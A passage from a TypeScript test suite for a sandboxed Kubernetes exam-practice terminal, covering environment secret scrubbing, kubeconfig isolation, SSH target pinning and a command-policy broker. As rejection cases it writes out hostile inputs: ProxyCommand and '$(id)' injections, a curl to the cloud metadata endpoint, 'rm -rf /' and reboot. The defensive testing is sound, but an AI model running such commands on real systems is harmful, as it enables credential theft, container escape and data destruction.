import assert from 'node:assert/strict';
import { randomBytes } from 'node:crypto';
import { execFile, execFileSync } from 'node:child_process';
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { createServer as createHttpServer, request as httpRequest } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import WebSocket from 'ws';

import { createCliServer } from '../src/cli.ts';
import { loadContent } from '../src/content.ts';
import {
  EXAM_ALIASES,
  NODE_POLICY_BASHRC,
  SANDBOX_LEARNER_HOSTNAME,
  SANDBOX_LEARNER_PS1,
  SANDBOX_LEARNER_USER,
  buildNodePolicyBashrc,
  examShellBootstrap,
} from '../src/examEnv.ts';
import { hashPassphrase } from '../src/lockscreen.ts';
import { createMainServer, recoverableSandboxSessionIds } from '../src/main.ts';
import { redactForLoki, resolveLokiShipperConfig } from '../src/observability.ts';
import { createPty } from '../src/pty.ts';
import { buildServer } from '../src/server.ts';
import { SessionManager } from '../src/sessions.ts';
import type { CommandResult, CommandRunner } from '../src/shell.ts';
import { openStore } from '../src/store.ts';
import { attachTerminal, prepareTerminalShell, type PtyProcessLike, type TerminalSocket } from '../src/terminal.ts';
import {
  TERMINAL_ADMIN_LOCKOUT_SECONDS,
  TerminalAdminController,
  resolveTerminalAdminConfig,
} from '../src/terminalAdmin.ts';
import {
  TERMINAL_COMMAND_PREVIEW_MAX_LEN,
  TERMINAL_INPUT_MAX_LINE_LENGTH,
  TERMINAL_POLICY_DENY_BINARIES,
  TERMINAL_POLICY_MAX_STRIKES,
  TerminalInputLineTracker,
  classifyTerminalCommand,
  evaluateDirectSshLine,
  sanitizeCommandPreview,
  tokenizeShellLine,
  tokenizeShellLineStrict,
  type ServerTerminalFrame,
} from '../src/terminalPolicy.ts';
import {
  DEFAULT_LOCAL_MAX_SANDBOXES,
  DEFAULT_PUBLIC_MAX_SANDBOXES,
  DEFAULT_SANDBOX_RUNTIME_DIR,
  BROKER_STDIN_IDLE_TIMEOUT_MS,
  MACOS_SANDBOX_BROKER_SOCKET_MAX_BYTES,
  SANDBOX_CONTAINER_BASHRC,
  SANDBOX_CONTAINER_BIN_DIR,
  SANDBOX_CONTAINER_BROKER_SOCKET,
  SANDBOX_CONTAINER_HOSTNAME,
  SANDBOX_CONTAINER_KUBECONFIG,
  SANDBOX_MOUNT_GUARD_SCRIPT,
  SANDBOX_MOUNT_INTEGRITY_EXIT_CODE,
  SandboxCapacityError,
  SandboxUnavailableError,
  TerminalSandboxManager,
  TerminalSessionBroker,
  assertStagedSandboxArtifacts,
  buildInteractiveNodeExecArgs,
  buildSandboxDockerRunArgs,
  buildSanitizedTerminalEnv,
  computeSandboxUidGid,
  createSandboxKubeconfig,
  formatDarwinBrokerSocketBind,
  formatDockerBindMount,
  isDedicatedSandboxRuntimeDir,
  parseAndPinSshArgs,
  provisionNodePolicyInContainer,
  resolveSandboxRuntimeDir,
  sandboxContainerNameFor,
  sandboxNetworkNameFor,
  sweepOrphanedSandboxArtifacts,
  sweepOrphanedTerminalSandboxes,
  writeDenyShims,
} from '../src/terminalSandbox.ts';
import {
  assertValidWorkspaceSubpath,
  deriveWorkspaceSubpath,
  labWorkspaceSubpath,
  mockWorkspaceSubpath,
  sandboxWorkspacePath,
} from '../src/workspace.ts';
import {
  createTestSandboxRuntimeDir,
  getSharedTestSandboxRuntimeDir,
} from './helpers/sandboxRuntimeDir.ts';
import {
  PREVIEW_ORIGIN,
  TopologyFakeNeonPgPool,
  buildBoundaryEnv,
  makeFakePty,
  seedAccountSession,
} from './topology/acceptance-fixtures.ts';

function generateEphemeralPassphrase(): string {
  // Generated dynamically per test run (CWE-798 compliant: zero static secrets).
  return `eph-${randomBytes(18).toString('base64url')}-9Z!`;
}

const SAMPLE_HOST_KUBECONFIG = `apiVersion: v1
kind: Config
clusters:
- name: kind-cka-test01
  cluster:
    certificate-authority-data: LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0t
    server: https://127.0.0.1:49152
contexts:
- name: kind-cka-test01
  context:
    cluster: kind-cka-test01
    user: kind-cka-test01
current-context: kind-cka-test01
users:
- name: kind-cka-test01
  user:
    client-certificate-data: LS0tLS1DRVJULT0t
    client-key-data: LS0tLS1LRVktLS0t
`;

function waitFor(condition: () => boolean, timeoutMs = 4_000): Promise<void> {
  return new Promise((resolveDone, rejectDone) => {
    const start = Date.now();
    const tick = () => {
      if (condition()) {
        resolveDone();
        return;
      }
      if (Date.now() - start > timeoutMs) {
        rejectDone(new Error('Timed out waiting for condition'));
        return;
      }
      setTimeout(tick, 10);
    };
    tick();
  });
}

function unixSocketPost(
  socketPath: string,
  path: string,
  headers: Record<string, string>,
  body: string,
): Promise<{ statusCode: number; body: string }> {
  return new Promise((resolveReq, rejectReq) => {
    const req = httpRequest(
      {
        socketPath,
        path,
        method: 'POST',
        headers: {
          ...headers,
          'content-length': Buffer.byteLength(body, 'utf8'),
        },
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on('data', (c: Buffer) => chunks.push(c));
        res.on('end', () => {
          resolveReq({
            statusCode: res.statusCode ?? 0,
            body: Buffer.concat(chunks).toString('utf8'),
          });
        });
      },
    );
    req.on('error', rejectReq);
    req.write(body);
    req.end();
  });
}

// ---------------------------------------------------------------------------
// 1. Layer 1: Strict PTY env scrubbing & zero secret leakage + EXAM_ALIASES
// ---------------------------------------------------------------------------

test('Layer 1: PTY env allowlist scrubs all process.env secrets and isolates HOME (including real PTY printenv)', { timeout: 30_000 }, async () => {
  const workDir = mkdtempSync(join(tmpdir(), 'cka-env-scrub-'));
  const secretSentinel = `sec_${randomBytes(12).toString('hex')}`;
  const injectedKeys = [
    'NEON_DATABASE_URL_PRODUCTION',
    'CKA_RUNNER_SIGNING_SECRET',
    'CKA_TERMINAL_ADMIN_PASSPHRASE_HASH',
    'CKA_TOKEN_ENCRYPTION_KEY',
    'CKA_METRICS_BEARER_TOKEN',
    'GOOGLE_CLIENT_SECRET',
    'GRAFANA_API_KEY',
    'AWS_SECRET_ACCESS_KEY',
  ] as const;
  const saved = new Map<string, string | undefined>();

  try {
    for (const k of injectedKeys) {
      saved.set(k, process.env[k]);
      process.env[k] = `${k}_${secretSentinel}`;
    }

    const scrubbed = buildSanitizedTerminalEnv({
      clusterName: 'cka-env01',
      kubeconfig: '/etc/cka-sandbox/kubeconfig',
      home: '/workspace',
      denyShimDir: '/etc/cka-sandbox/bin',
    });
    assert.deepEqual(
      Object.keys(scrubbed).sort(),
      ['CKA_CLUSTER', 'ETCDCTL_API', 'HOME', 'KUBECONFIG', 'LANG', 'PATH', 'TERM'],
    );
    assert.equal(scrubbed.HOME, '/workspace');
    assert.equal(scrubbed.PATH?.split(':')[0], '/etc/cka-sandbox/bin');

    const shell = prepareTerminalShell({
      clusterName: 'cka-env01',
      kubeconfig: join(workDir, 'k.conf'),
      workDir,
    });
    assert.deepEqual(
      Object.keys(shell.env).sort(),
      ['CKA_CLUSTER', 'ETCDCTL_API', 'HOME', 'KUBECONFIG', 'LANG', 'PATH', 'TERM'],
    );
    assert.notEqual(shell.env.HOME, process.env.HOME);
    for (const k of injectedKeys) {
      assert.equal(shell.env[k], undefined, `${k} must not leak into TerminalShell.env`);
    }

    // Spawn a real PTY and verify `printenv` contains 0 injected secrets.
    const pty = await createPty(shell);
    const out: string[] = [];
    let exited = false;
    pty.onData((chunk) => out.push(chunk));
    pty.onExit(() => {
      exited = true;
    });
    pty.write('printenv; printf "ENV_CHECK_%s\\n" "DONE"\nexit\n');
    await waitFor(() => exited || out.join('').includes('ENV_CHECK_DONE'), 15_000);
    pty.kill();

    const transcript = out.join('');
    assert.equal(transcript.includes(secretSentinel), false, 'Real PTY printenv must never leak process.env secrets');
    for (const k of injectedKeys) {
      assert.equal(transcript.includes(k), false, `Real PTY must not contain ${k}`);
    }
    assert.match(transcript, /CKA_CLUSTER=cka-env01/);
    assert.match(transcript, /ETCDCTL_API=3/);
  } finally {
    for (const [k, v] of saved.entries()) {
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
    }
    rmSync(workDir, { recursive: true, force: true });
  }
});

test('Layer 1: EXAM_ALIASES removes d/de docker aliases while preserving all CKA kubectl aliases', () => {
  assert.equal('d' in EXAM_ALIASES, false);
  assert.equal('de' in EXAM_ALIASES, false);
  assert.equal(EXAM_ALIASES.k, 'kubectl');
  assert.equal(EXAM_ALIASES.kgp, 'kubectl get pods');
  assert.equal(EXAM_ALIASES.kgs, 'kubectl get svc');
  assert.equal(EXAM_ALIASES.kgn, 'kubectl get nodes');
  assert.equal(EXAM_ALIASES.kd, 'kubectl describe');
  assert.equal(EXAM_ALIASES.kaf, 'kubectl apply -f');
  assert.equal(EXAM_ALIASES.kdel, 'kubectl delete');

  const rc = examShellBootstrap({ clusterName: 'cka-alias', kubeconfig: '/tmp/k' });
  assert.equal(/^d\(\)/m.test(rc), false);
  assert.equal(/^de\(\)/m.test(rc), false);
  assert.match(rc, /^k\(\) \{ kubectl "\$@"; \}/m);
});

test('SBXSTATIC-01: manifest redirections forward from read-only workstation to writable control-plane node', () => {
  const command = 'kubectl run x --image=nginx --port=80 $do > /etc/kubernetes/manifests/static.yaml';
  const rc = examShellBootstrap({
    clusterName: 'cka-static-route',
    kubeconfig: '/etc/cka-sandbox/kubeconfig',
    sandboxBroker: {
      socketPath: '/run/cka-ssh/broker.sock',
      token: 'static-route-token',
      context: 'workstation',
    },
  });
  const nodeRc = buildNodePolicyBashrc();

  // This is the exact preview command that previously redirected into the
  // learner container's read-only root filesystem. The DEBUG trap forwards it
  // as one remote command so the redirection is evaluated on the node.
  assert.match(rc, /\*"\/etc\/kubernetes\/manifests\/"\*\)/);
  assert.equal(
    rc.includes('__forward_cmd=${__forward_cmd//\\$do/--dry-run=client -o yaml}'),
    true,
  );
  assert.match(rc, /cka_ssh control-plane "\$__forward_cmd"/);
  assert.match(rc, /return 1/);
  assert.match(rc, /FUNCNAME\[1\]:-.*__cka_policy_debug/);
  assert.equal(rc.includes('__CKA_IN_POLICY_TRAP'), false);
  assert.equal(rc.includes('__CKA_IN_POLICY_TRAP=1'), false);
  assert.match(rc, /export do='--dry-run=client -o yaml'/);
  assert.equal(command.includes('/etc/kubernetes/manifests/static.yaml'), true);
  assert.match(nodeRc, /export do='--dry-run=client -o yaml'/);
});

// ---------------------------------------------------------------------------
// 2. Layer 1: TSB-EDGE-01 kubeconfig isolation, TSB-EDGE-02 SSH pinning & broker
// ---------------------------------------------------------------------------

test('TSB-EDGE-01: createSandboxKubeconfig writes separate 0600 container kubeconfig without touching host grader kubeconfig', () => {
  const dir = mkdtempSync(join(tmpdir(), 'cka-kc-iso-'));
  try {
    const hostKc = join(dir, 'host.kubeconfig');
    const sandboxKc = join(dir, 'sandbox.kubeconfig');
    writeFileSync(hostKc, SAMPLE_HOST_KUBECONFIG, 'utf8');

    createSandboxKubeconfig(hostKc, 'cka-test01', sandboxKc);

    // Host grader kubeconfig MUST remain byte-for-byte untouched!
    assert.equal(readFileSync(hostKc, 'utf8'), SAMPLE_HOST_KUBECONFIG);

    // Separate sandbox kubeconfig targets internal DNS name with full TLS CA preserved & 0600 mode.
    const sbxText = readFileSync(sandboxKc, 'utf8');
    assert.match(sbxText, /https:\/\/cka-test01-control-plane:6443/);
    assert.match(sbxText, /certificate-authority-data: LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0t/);
    assert.equal(sbxText.includes('127.0.0.1'), false);
    assert.equal(sbxText.includes('host.docker.internal'), false);
    assert.equal(statSync(sandboxKc).mode & 0o777, 0o600);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('TSB-EDGE-02: parseAndPinSshArgs and TerminalSessionBroker pin targets, reject leading - flags, use argv docker exec, and enforce node policy', async () => {
  // Valid targets pinned strictly to server-side cluster name
  assert.deepEqual(parseAndPinSshArgs(['control-plane'], 'cka-abc123'), {
    ok: true,
    containerName: 'cka-abc123-control-plane',
    nodeSuffix: 'control-plane',
    remoteCommand: null,
  });
  assert.deepEqual(parseAndPinSshArgs(['root@control-plane', 'crictl', 'ps'], 'cka-abc123'), {
    ok: true,
    containerName: 'cka-abc123-control-plane',
    nodeSuffix: 'control-plane',
    remoteCommand: 'crictl ps',
  });
  assert.deepEqual(parseAndPinSshArgs(['worker'], 'cka-abc123'), {
    ok: true,
    containerName: 'cka-abc123-worker',
    nodeSuffix: 'worker',
    remoteCommand: null,
  });
  assert.deepEqual(parseAndPinSshArgs(['worker2', 'journalctl -u kubelet -n 10'], 'cka-abc123'), {
    ok: true,
    containerName: 'cka-abc123-worker2',
    nodeSuffix: 'worker2',
    remoteCommand: 'journalctl -u kubelet -n 10',
  });
  assert.deepEqual(parseAndPinSshArgs(['cka-abc123-control-plane'], 'cka-abc123'), {
    ok: true,
    containerName: 'cka-abc123-control-plane',
    nodeSuffix: 'control-plane',
    remoteCommand: null,
  });
  assert.deepEqual(parseAndPinSshArgs(['node01'], 'cka-abc123'), {
    ok: true,
    containerName: 'cka-abc123-worker',
    nodeSuffix: 'worker',
    remoteCommand: null,
  });

  // Reject ALL leading `-` flags, cross-cluster targets, arbitrary containers, and metacharacters
  const rejectedTargets: string[][] = [
    [],
    ['-oProxyCommand=id', 'control-plane'],
    ['-o', 'ProxyCommand=id', 'control-plane'],
    ['-J', 'bastion', 'control-plane'],
    ['-L', '8080:127.0.0.1:80', 'control-plane'],
    ['-R', '9000:localhost:22', 'control-plane'],
    ['-D', '1080', 'control-plane'],
    ['-i', '/etc/passwd', 'control-plane'],
    ['--version'],
    ['cka-other999-control-plane'],
    ['cka-backend'],
    ['postgres'],
    ['control-plane;id'],
    ['control-plane$(id)'],
    ['user@control-plane'],
    ['../control-plane'],
  ];
  for (const args of rejectedTargets) {
    const res = parseAndPinSshArgs(args, 'cka-abc123');
    assert.equal(res.ok, false, `Expected ssh args ${JSON.stringify(args)} to be rejected`);
  }

  // Test TerminalSessionBroker: argv docker exec, node-mode policy allows systemctl/crictl/kubeadm/journalctl
  // with 0 warnings/strikes while blocking escapes/power/IMDS/destructive commands before exec!
  const dir = mkdtempSync(join(tmpdir(), 'cka-broker-'));
  const socketPath = join(dir, 'broker.sock');
  const token = randomBytes(32).toString('hex');
  const recordedCalls: Array<{ cmd: string; args: string[] }> = [];
  const policyEvents: Array<{ code: string; severity: string }> = [];

  const fakeRunner: CommandRunner = {
    async run(cmd, args): Promise<CommandResult> {
      recordedCalls.push({ cmd, args: [...args] });
      return { code: 0, stdout: 'active (running)\n', stderr: '' };
    },
  };

  const broker = new TerminalSessionBroker({
    sessionId: 'sess-broker-1',
    clusterName: 'cka-abc123',
    socketPath,
    token,
    runner: fakeRunner,
    isAdminOverrideActive: () => false,
    onPolicyEvent: (ev) => policyEvents.push({ code: ev.decision.code, severity: ev.decision.severity }),
  });

  try {
    await broker.start();
    assert.equal(statSync(socketPath).mode & 0o777, 0o600);

    // Unauthenticated socket request is rejected with 403
    const unauth = await unixSocketPost(socketPath, '/policy-check', {}, 'reboot');
    assert.equal(unauth.statusCode, 403);

    // Legitimate node tools run via argv `docker exec -i` with 0 warnings & 0 strikes
    for (const cmd of [
      'systemctl status kubelet',
      'journalctl -u kubelet -n 20',
      'crictl ps',
      'kubeadm version',
    ]) {
      const r = await broker.executeSshArgs(['control-plane', cmd]);
      assert.equal(r.exitCode, 0);
      assert.equal(r.stdout, 'active (running)\n');
    }
    assert.equal(policyEvents.length, 0);
    assert.equal(recordedCalls.length, 4);
    assert.equal(recordedCalls[0]!.cmd, 'docker');
    assert.equal(recordedCalls[0]!.args[0], 'exec');
    assert.equal(recordedCalls[0]!.args[1], '-i');
    assert.ok(recordedCalls[0]!.args.includes('cka-abc123-control-plane'));
    assert.ok(recordedCalls[0]!.args.includes('KUBECONFIG=/etc/kubernetes/admin.conf'));

    // Blocked commands inside `ssh control-plane` are blocked BEFORE `docker exec`
    for (const [cmd, expectedCode] of [
      ['reboot', 'HOST_POWER_CONTROL'],
      ['systemctl poweroff', 'HOST_POWER_CONTROL'],
      ['docker ps', 'CONTAINER_OR_HOST_ESCAPE'],
      ['curl http://169.254.169.254/latest/meta-data/', 'NETWORK_OR_IMDS_ABUSE'],
      ['rm -rf /', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ] as const) {
      const r = await broker.executeSshArgs(['control-plane', cmd]);
      assert.equal(r.exitCode, 126, `Expected exit 126 for blocked node cmd: ${cmd}`);
      assert.equal(policyEvents[policyEvents.length - 1]!.code, expectedCode);
    }
    assert.equal(recordedCalls.length, 4, 'Blocked ssh commands must never invoke docker exec');

    // Leading `-` flag rejected via HTTP socket with exit 255 and 0 docker calls
    const flagRes = await unixSocketPost(
      socketPath,
      '/ssh/exec',
      { 'x-cka-broker-token': token, 'content-type': 'application/json' },
      JSON.stringify({ args: ['-oProxyCommand=id', 'control-plane'] }),
    );
    assert.equal(flagRes.statusCode, 200);
    assert.equal((JSON.parse(flagRes.body) as { exitCode: number }).exitCode, 255);
    assert.equal(recordedCalls.length, 4);
  } finally {
    await broker.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test('broker request body timeout is cleared after end while slow bodies still fail closed', { timeout: 25_000 }, async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cka-broker-body-timeout-'));
  const socketPath = join(dir, 'broker.sock');
  const token = randomBytes(32).toString('hex');
  const runner: CommandRunner = {
    async run(): Promise<CommandResult> {
      // This deliberately exceeds the request-body idle timeout. Once the
      // body has ended, the broker must let the docker exec finish normally.
      await new Promise((resolve) => setTimeout(resolve, BROKER_STDIN_IDLE_TIMEOUT_MS + 300));
      return { code: 0, stdout: 'rm-ok\n', stderr: '' };
    },
  };
  const broker = new TerminalSessionBroker({
    sessionId: 'sess-broker-body-timeout',
    clusterName: 'cka-timeout',
    socketPath,
    token,
    runner,
    isAdminOverrideActive: () => false,
    onPolicyEvent: () => {},
  });
  try {
    await broker.start();
    const completed = await unixSocketPost(
      socketPath,
      '/ssh/exec',
      { 'x-cka-broker-token': token, 'content-type': 'application/json' },
      JSON.stringify({ args: ['control-plane', 'tee /etc/kubernetes/manifests/static-web.yaml'], stdin: 'rm-ok\n' }),
    );
    assert.equal(completed.statusCode, 200);
    assert.equal((JSON.parse(completed.body) as { exitCode: number }).exitCode, 0);

    const slowBody = await new Promise<{ statusCode?: number; error?: Error }>((resolveSlow) => {
      const body = JSON.stringify({ args: ['control-plane', 'tee /etc/kubernetes/manifests/static-web.yaml'], stdin: 'slow\n' });
      const req = httpRequest({
        socketPath,
        path: '/ssh/exec',
        method: 'POST',
        headers: {
          'x-cka-broker-token': token,
          'content-type': 'application/json',
          'content-length': Buffer.byteLength(body, 'utf8'),
        },
      }, (res) => {
        res.resume();
        res.on('end', () => resolveSlow({ statusCode: res.statusCode ?? 0 }));
      });
      req.on('error', (error) => resolveSlow({ error }));
      req.write(body.slice(0, 1));
      setTimeout(() => req.end(body.slice(1)), BROKER_STDIN_IDLE_TIMEOUT_MS + 250);
    });
    assert.ok(slowBody.statusCode === 413 || slowBody.error, 'slow request body must be rejected');
  } finally {
    await broker.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------
// 3. Layer 1: SRE EC2 t3.small Docker Sandbox Args, Lifecycle & Guardrails
// ---------------------------------------------------------------------------

test('SRE EC2 t3.small: dynamic UID/GID, hardened docker run flags, 1-container replacement, max-3 cap, network reuse, ordered teardown, orphan sweep, and fail-closed public mode', async () => {
  // Dynamic non-root UID/GID (EC2 runs as uid=1001(cka), root uid=0 falls back to 1000:1000)
  assert.deepEqual(computeSandboxUidGid(() => 1001, () => 1001), { uid: 1001, gid: 1001 });
  assert.deepEqual(computeSandboxUidGid(() => 0, () => 0), { uid: 1000, gid: 1000 });

  // Verify exact hardened docker run argv array (including SEC-40-02 single-socket bind mount)
  const runArgs = buildSandboxDockerRunArgs({
    sessionId: 'sess-sre-01',
    clusterName: 'cka-sre01',
    image: 'kindest/node:v1.35.1',
    networkName: 'cka-sbx-net-sesssre01',
    sandboxKubeconfigPath: '/tmp/sbx/kubeconfig',
    rcFilePath: '/tmp/sbx/bashrc',
    denyShimDir: '/tmp/sbx/bin',
    hostBrokerSocket: '/tmp/sbx/broker/broker.sock',
    uid: 1001,
    gid: 1001,
  });
  assert.ok(runArgs.includes('--rm'));
  assert.ok(runArgs.includes('--init'));
  assert.ok(runArgs.includes('--cap-drop=ALL'));
  assert.ok(runArgs.includes('--security-opt=no-new-privileges'));
  assert.ok(runArgs.includes('--read-only'));
  assert.ok(runArgs.includes('--pids-limit=64'));
  assert.ok(runArgs.includes('--memory=192m'));
  assert.ok(runArgs.includes('--memory-swap=192m'));
  assert.ok(runArgs.includes('--cpus=0.5'));
  assert.ok(runArgs.includes('--pull=never'));
  assert.ok(runArgs.includes('cka.sandbox=terminal'));
  assert.ok(runArgs.includes('1001:1001'));
  assert.ok(runArgs.includes('/tmp:rw,noexec,nosuid,nodev,size=64m,mode=1777'));
  assert.ok(runArgs.includes('/workspace:rw,noexec,nosuid,nodev,size=64m,uid=1001,gid=1001,mode=0700'));
  assert.ok(runArgs.includes('fsize=67108864:67108864'));
  assert.ok(runArgs.includes('nofile=1024:1024'));
  assert.ok(runArgs.includes('/bin/bash'));
  assert.ok(runArgs.includes(`type=bind,source=/tmp/sbx/kubeconfig,target=${SANDBOX_CONTAINER_KUBECONFIG},readonly`));
  assert.ok(runArgs.includes(`type=bind,source=/tmp/sbx/bashrc,target=${SANDBOX_CONTAINER_BASHRC},readonly`));
  assert.ok(runArgs.includes(`type=bind,source=/tmp/sbx/bin,target=${SANDBOX_CONTAINER_BIN_DIR},readonly`));
  assert.ok(runArgs.includes(`type=bind,source=/tmp/sbx/broker/broker.sock,target=${SANDBOX_CONTAINER_BROKER_SOCKET}`));
  assert.equal(runArgs.includes('-v'), false, 'SBXSTAGE-03: must use --mount type=bind instead of legacy -v');
  assert.equal(runArgs.some((a) => a.includes('/tmp/sbx/broker,target=/run/cka-ssh')), false, 'SEC-40-02: must bind-mount single socket file, never parent directory');
  assert.equal(runArgs.some((a) => a.includes('docker.sock')), false);
  assert.equal(runArgs.some((a) => a.includes('--network=host') || a === 'host'), false);
  assert.equal(runArgs.some((a) => a.includes('host.docker.internal')), false);

  // Verify `0555` deny-shims permissions
  const workDir = mkdtempSync(join(tmpdir(), 'cka-sre-mgr-'));
  const runtimeFixture = createTestSandboxRuntimeDir('sre-mgr-');
  try {
    const shimDir = join(workDir, 'shims');
    writeDenyShims(shimDir, '/run/cka-ssh/broker.sock', 'tok123');
    assert.equal(statSync(join(shimDir, 'docker')).mode & 0o777, 0o555);
    assert.equal(statSync(join(shimDir, 'reboot')).mode & 0o777, 0o555);

    const hostKc = join(workDir, 'host.kubeconfig');
    writeFileSync(hostKc, SAMPLE_HOST_KUBECONFIG, 'utf8');

    // Recorded fake Docker daemon tracking networks & containers
    const dockerLog: string[][] = [];
    const createdNetworks = new Set<string>();
    const fakeDockerRunner: CommandRunner = {
      async run(cmd, args): Promise<CommandResult> {
        assert.equal(cmd, 'docker');
        dockerLog.push([...args]);
        if (args[0] === 'inspect' && args[2] === '{{.Config.Image}}') {
          return { code: 0, stdout: 'kindest/node:v1.35.1\n', stderr: '' };
        }
        if (args[0] === 'inspect' && args[2]?.includes('IPAddress')) {
          return { code: 0, stdout: '172.25.0.2\n', stderr: '' };
        }
        if (args[0] === 'network' && args[1] === 'inspect') {
          const name = args[args.length - 1]!;
          return createdNetworks.has(name)
            ? { code: 0, stdout: `netid-${name}\n`, stderr: '' }
            : { code: 1, stdout: '', stderr: 'not found' };
        }
        if (args[0] === 'network' && args[1] === 'create') {
          const name = args[args.length - 1]!;
          createdNetworks.add(name);
          return { code: 0, stdout: `netid-${name}\n`, stderr: '' };
        }
        if (args[0] === 'network' && args[1] === 'rm') {
          const name = args[args.length - 1]!;
          createdNetworks.delete(name);
          return { code: 0, stdout: `${name}\n`, stderr: '' };
        }
        return { code: 0, stdout: '', stderr: '' };
      },
    };

    // Public mode defaults to maxSandboxes = 3 (local defaults to 8)
    const localMgr = new TerminalSandboxManager({ runner: fakeDockerRunner, env: {}, tempBaseDir: workDir });
    assert.equal(localMgr.maxSandboxes, DEFAULT_LOCAL_MAX_SANDBOXES);

    const mgr = new TerminalSandboxManager({
      runner: fakeDockerRunner,
      env: { CKA_PUBLIC_MODE: 'true', CKA_SANDBOX_RUNTIME_DIR: runtimeFixture.dir },
      publicMode: true,
    });
    assert.equal(mgr.maxSandboxes, DEFAULT_PUBLIC_MAX_SANDBOXES);

    // Launch 3 concurrent sessions (fills capacity 3/3)
    const launch1 = await mgr.prepareLaunch({
      sessionId: 'sess-cap-1',
      clusterName: 'cka-cap1',
      kubeconfig: hostKc,
      isAdminOverrideActive: () => false,
      onPolicyEvent: () => {},
    });
    assert.equal(launch1.mode, 'container');
    assert.equal(launch1.shell, 'docker');
    assert.equal(mgr.activeContainerCount(), 1);

    await mgr.prepareLaunch({
      sessionId: 'sess-cap-2',
      clusterName: 'cka-cap2',
      kubeconfig: hostKc,
      isAdminOverrideActive: () => false,
      onPolicyEvent: () => {},
    });
    await mgr.prepareLaunch({
      sessionId: 'sess-cap-3',
      clusterName: 'cka-cap3',
      kubeconfig: hostKc,
      isAdminOverrideActive: () => false,
      onPolicyEvent: () => {},
    });
    assert.equal(mgr.activeContainerCount(), 3);

    // 4th distinct session MUST fail closed with SandboxCapacityError (never spawns container #4)
    await assert.rejects(
      () =>
        mgr.prepareLaunch({
          sessionId: 'sess-cap-4',
          clusterName: 'cka-cap4',
          kubeconfig: hostKc,
          isAdminOverrideActive: () => false,
          onPolicyEvent: () => {},
        }),
      (err: unknown) => err instanceof SandboxCapacityError,
    );
    assert.equal(mgr.activeContainerCount(), 3);

    // Reconnecting existing session `sess-cap-1` replaces its container in-place,
    // reuses its slot AND reuses its `--internal` network (no 2nd `network create`)!
    const netCreatesBefore = dockerLog.filter(
      (a) => a[0] === 'network' && a[1] === 'create' && a.includes(sandboxNetworkNameFor('sess-cap-1')),
    ).length;
    assert.equal(netCreatesBefore, 1);

    await mgr.prepareLaunch({
      sessionId: 'sess-cap-1',
      clusterName: 'cka-cap1',
      kubeconfig: hostKc,
      isAdminOverrideActive: () => false,
      onPolicyEvent: () => {},
    });
    assert.equal(mgr.activeContainerCount(), 3);
    const netCreatesAfter = dockerLog.filter(
      (a) => a[0] === 'network' && a[1] === 'create' && a.includes(sandboxNetworkNameFor('sess-cap-1')),
    ).length;
    assert.equal(netCreatesAfter, 1, 'Reconnect must reuse existing per-session --internal network');
    assert.ok(
      dockerLog.some((a) => a[0] === 'rm' && a[1] === '-f' && a[2] === sandboxContainerNameFor('sess-cap-1')),
      'Reconnect must force-reap prior container before launching replacement',
    );

    // Ordered teardown (`SRE` #2): `docker network disconnect -f` MUST precede `docker network rm`
    const logLenBeforeTeardown = dockerLog.length;
    await mgr.teardownSessionSandbox('sess-cap-1');
    const teardownOps = dockerLog.slice(logLenBeforeTeardown);
    const rmContainerIdx = teardownOps.findIndex(
      (a) => a[0] === 'rm' && a[1] === '-f' && a[2] === sandboxContainerNameFor('sess-cap-1'),
    );
    const disconnectIdx = teardownOps.findIndex(
      (a) => a[0] === 'network' && a[1] === 'disconnect' && a[2] === '-f',
    );
    const rmNetIdx = teardownOps.findIndex(
      (a) => a[0] === 'network' && a[1] === 'rm' && a[2] === sandboxNetworkNameFor('sess-cap-1'),
    );
    assert.ok(rmContainerIdx >= 0, 'Teardown must docker rm -f container');
    assert.ok(disconnectIdx >= 0, 'Teardown must docker network disconnect -f control-plane');
    assert.ok(rmNetIdx > disconnectIdx, 'docker network disconnect -f must run BEFORE docker network rm');

    await mgr.close();

    // Fail-closed in public/production mode: CKA_TERMINAL_SANDBOX_MODE=host rejected & Docker failure throws SandboxUnavailableError
    const hostModePublicMgr = new TerminalSandboxManager({
      runner: fakeDockerRunner,
      env: {
        CKA_PUBLIC_MODE: 'true',
        CKA_TERMINAL_SANDBOX_MODE: 'host',
        CKA_SANDBOX_RUNTIME_DIR: runtimeFixture.dir,
      },
      publicMode: true,
    });
    await assert.rejects(
      () =>
        hostModePublicMgr.prepareLaunch({
          sessionId: 'sess-fail-host',
          clusterName: 'cka-fail1',
          kubeconfig: hostKc,
          isAdminOverrideActive: () => false,
          onPolicyEvent: () => {},
        }),
      (err: unknown) => err instanceof SandboxUnavailableError,
    );

    const brokenDockerRunner: CommandRunner = {
      async run() {
        return { code: 1, stdout: '', stderr: 'Cannot connect to Docker daemon' };
      },
    };
    const brokenPublicMgr = new TerminalSandboxManager({
      runner: brokenDockerRunner,
      env: { CKA_PRODUCTION_BOUNDARY: 'true', CKA_SANDBOX_RUNTIME_DIR: runtimeFixture.dir },
      productionBoundary: true,
    });
    await assert.rejects(
      () =>
        brokenPublicMgr.prepareLaunch({
          sessionId: 'sess-fail-docker',
          clusterName: 'cka-fail2',
          kubeconfig: hostKc,
          isAdminOverrideActive: () => false,
          onPolicyEvent: () => {},
        }),
      (err: unknown) => err instanceof SandboxUnavailableError,
    );

    // Startup/shutdown orphan sweep disconnects attached containers BEFORE `docker network rm`
    const sweepOps: string[][] = [];
    const sweepRunner: CommandRunner = {
      async run(_cmd, args): Promise<CommandResult> {
        sweepOps.push([...args]);
        if (args[0] === 'ps') return { code: 0, stdout: 'ctr-orphan-1\nctr-orphan-2\n', stderr: '' };
        if (args[0] === 'network' && args[1] === 'ls') return { code: 0, stdout: 'net-orphan-1\n', stderr: '' };
        if (args[0] === 'network' && args[1] === 'inspect') return { code: 0, stdout: 'cp-attached-1\n', stderr: '' };
        return { code: 0, stdout: '', stderr: '' };
      },
    };
